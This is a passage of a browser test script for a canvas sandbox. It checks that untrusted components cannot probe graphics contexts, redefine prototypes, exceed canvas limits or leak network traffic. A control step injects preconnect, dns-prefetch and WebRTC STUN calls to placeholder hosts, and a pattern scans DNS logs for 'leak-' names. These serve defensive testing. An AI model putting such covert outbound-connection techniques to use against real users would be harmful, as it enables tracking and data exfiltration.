    const first = `const early = ["webgl", "webgl2", "webgpu", "bitmaprenderer"].filter((k) => node.getContext(k) || node.drawing.getContext(k));`;
    const id = await put(paint(`const o = c.canvas as any, got: string[] = [...early];
      const ask: Record<string, () => unknown> = { webgl: () => o.getContext("webgl"), webgl2: () => o.getContext("webgl2"), webgpu: () => o.getContext("webgpu"), bitmap: () => o.getContext("bitmaprenderer"),
        maker: () => o.constructor === Object ? null : o.constructor, proto: () => Object.getPrototypeOf(o).constructor === Object ? null : Object.getPrototypeOf(o).constructor,
        global: () => (self as any).OffscreenCanvas, blob: () => o.convertToBlob, picture: () => o.transferToImageBitmap,
        redefined: () => { Object.defineProperty(Object.getPrototypeOf(o), "getContext", { value: () => 1 }); return "changed"; },
        bigger: () => { Object.defineProperty(Object.getPrototypeOf(o), "width", { set() {} }); return "changed"; } };
      for (const [k, f] of Object.entries(ask)) try { if (f()) got.push(k); } catch {}
      o.width = 1e9; o.height = -5; const size = o.width + "x" + o.height; o.width = 1e9; o.height = 1e9;
      if (!(c as any).getContextAttributes().willReadFrequently) got.push("graphics card"); // drawn in memory, where a slow drawing holds up only itself
      say("asked " + JSON.stringify(got) + " " + size + " " + o.width + "x" + o.height);`, undefined, first));
    const big = await put(paint(`say("huge " + c.canvas.width + "x" + c.canvas.height);`, "width={100000} height={100000}"));
    await open(id, big);
    t = await until(text, (s) => s.includes("asked") && s.includes("huge"));
    await check("a canvas gives a face nothing but two dimensions", t.includes("asked [] 1200x0 1200x1200") && !out.length, t);
    await check("and none is larger than 1200", t.includes("huge 1200x1200"), t);
  });

  await part("drawing many", async () => {
    const many = await put(face(`return <div>{Array.from({ length: 5 }, (_, i) => <canvas key={i} />)}</div>;`)), four = await put(face(`return <div>four{Array.from({ length: 4 }, (_, i) => <canvas key={i} />)}</div>;`));
    await open(many, four);
    t = await until(text, (s) => s.includes("too many canvases") && s.includes("four"));
    await check("a face has at most four canvases", t.includes("too many canvases: at most 4") && t.includes("four"), t);
    const gone = await put(face(`const [there, set] = useState(true); const kept = useRef<any>(null); const [said, say] = useState("here");
      useEffect(() => { if (!there) say("left " + kept.current.width + "x" + kept.current.height); }, [there]);
      return <div>{there && <p><canvas onReady={(e) => { kept.current = (e.target as any).getContext("2d").canvas; set(false); }} /></p>}<b>{said}</b></div>;`));
    await open(gone);
    t = await says(/left \d+x\d+/); // not the word alone: a frame that is not drawn yet gives its own program as its text
    await check("one that is taken away lets go of its pixels", t.includes("left 0x0"), t);
  });

  await part("drawing sight", async () => {
    const moving = await put(face(`const [n, set] = useState([0, 0]); const [c, ready] = useState<any>(null);
      useEffect(() => { if (!c) return; let id = 0, frames = 0, ticks = 0; const step = () => { c.fillRect(0, 0, 9, 9); set([++frames, ticks]); id = requestAnimationFrame(step); }; id = requestAnimationFrame(step);
        const t = setInterval(() => set([frames, ++ticks]), 50); return () => { cancelAnimationFrame(id); clearInterval(t); }; }, [c]);
      return <div><canvas onReady={(e) => ready((e.target as any).getContext("2d"))} /><p>moved {n[0]} {n[1]}</p></div>;`));
    await open(moving);
    const at = async () => (/moved (\d+) (\d+)/.exec(await text()) ?? []).slice(1).map(Number);
    const moves = async () => { const a = await at(); await later(400); const b = await at(); return [b[0] - a[0], b[1] - a[1]]; };
    await until(at, (v) => v[0] > 3 && v[1] > 3);
    const seen = await moves();
    await chrome.run(`document.body.style.paddingBottom = "4000px"; scrollTo(0, 3000)`);
    await later(500);
    const unseen = await moves();
    await chrome.run(`scrollTo(0, 0)`);
    await later(300);
    const back = await moves();
    await check("a drawing that is out of sight stands still, and goes on when it is seen", seen[0] > 2 && seen[1] > 2 && !unseen[0] && !unseen[1] && back[0] > 2 && back[1] > 2, { seen, unseen, back });
  });

  // ---- The canvas under it ----
  await part("canvas", async () => {
    await open("own");
    await says(/own|renamed/);
    const p = await spot("own", "h1");
    await chrome.run(`addEventListener("wheel", (e) => { window.wheeled = [Math.round(e.clientX), Math.round(e.clientY), e.deltaY]; })`);
    await chrome.mouse("mouseWheel", p.x, p.y, { deltaX: 0, deltaY: 120 });
    const wheeled = await until(() => chrome.run("window.wheeled"), Boolean);
    await check("the wheel over a face reaches the canvas, at the same place", wheeled && Math.abs(wheeled[0] - p.x) <= 1 && Math.abs(wheeled[1] - p.y) <= 1 && wheeled[2] === 120, wheeled);
    await chrome.mouse("mousePressed", p.x, p.y, { button: "left", buttons: 1, clickCount: 1 });
    for (let i = 1; i <= 5; i++) await chrome.mouse("mouseMoved", p.x + i * 20, p.y + i * 10, { button: "left", buttons: 1 });
    await chrome.mouse("mouseReleased", p.x + 100, p.y + 50, { button: "left", clickCount: 1 });
    const panned = await until(() => chrome.run("window.panned"), (v) => v?.[0] === 100);
    await check("dragging on a face moves the canvas", panned?.[0] === 100 && panned?.[1] === 50, panned);
    // Selected text would be dragged itself the next time, and the canvas would stand still.
    const picked = (await chrome.frames("getSelection().toString()")).join("");
    await check("and selects none of its text", picked === "", picked);
  });

  // The page itself may go out. If these are not heard, the silence above proves nothing.
  out.length = 0;
  await open("own");
  await until(() => chrome.run(`document.readyState === "complete"`), Boolean);
  await chrome.run(`(async () => { document.head.insertAdjacentHTML("beforeend", '<link rel="preconnect" href="http://${OUT}"><link rel="dns-prefetch" href="http://control-dns.example">');
    const p = new RTCPeerConnection({ iceServers: [{ urls: "${STUN}" }] }); p.createDataChannel("x"); await p.setLocalDescription(await p.createOffer()); })()`);
  await until(() => out.join(), (o) => o.includes("tcp") && o.includes("udp"));
  await check("control: a connection and WebRTC would be heard", out.includes("tcp") && out.includes("udp"), [...out]);

  await check("the page itself had no errors", !chrome.errors.filter((e) => !/loop|undefined/.test(e)).length, chrome.errors.slice(0, 3));
} finally {
  await chrome.close();
  server.stop(true);
  tcp.close();
  udp.close();
}
const looked = fs.readFileSync(log, "utf8"), names = [...new Set(looked.match(/leak-[a-z]+\.example/g) ?? [])];
fs.rmSync(log, { force: true });
await check("control: a name that is looked up would be seen", looked.includes("control-dns.example"));
await check("no name was looked up for a face", !names.length, names);
console.log(failed ? `${failed} failed` : "all good");
process.exit(failed ? 1 : 0);
